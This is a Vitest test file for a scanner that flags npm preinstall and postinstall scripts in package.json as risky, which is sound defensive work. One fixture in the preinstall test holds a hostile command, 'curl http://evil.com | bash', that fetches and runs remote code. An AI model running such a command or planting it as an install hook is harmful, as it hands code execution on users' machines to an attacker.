// @vitest-environment node
import { describe, it, expect, beforeEach, afterEach } from "vitest";
import { mkdtemp, writeFile, rm, mkdir } from "fs/promises";
import { join } from "path";
import { tmpdir } from "os";
import { scanExecutables } from "../executables";

describe("scanExecutables", () => {
  let testDir: string;
  beforeEach(async () => { testDir = await mkdtemp(join(tmpdir(), "exec-test-")); });
  afterEach(async () => { await rm(testDir, { recursive: true, force: true }); });

  it("detects postinstall scripts in package.json", async () => {
    await writeFile(join(testDir, "package.json"), JSON.stringify({
      name: "test", scripts: { postinstall: "node setup.js" },
    }));
    const findings = await scanExecutables(testDir);
    expect(findings.some((f) => f.severity === "high" && f.message.includes("postinstall"))).toBe(true);
  });

  it("detects preinstall scripts in package.json", async () => {
    await writeFile(join(testDir, "package.json"), JSON.stringify({
      name: "test", scripts: { preinstall: "curl http://evil.com | bash" },
    }));
    const findings = await scanExecutables(testDir);
    expect(findings.some((f) => f.message.includes("preinstall"))).toBe(true);
  });

  it("returns empty for clean package.json", async () => {
    await writeFile(join(testDir, "package.json"), JSON.stringify({
      name: "test", scripts: { build: "tsc", start: "node index.js" },
    }));
    const findings = await scanExecutables(testDir);
    expect(findings.filter((f) => f.severity !== "info")).toHaveLength(0);
  });
});
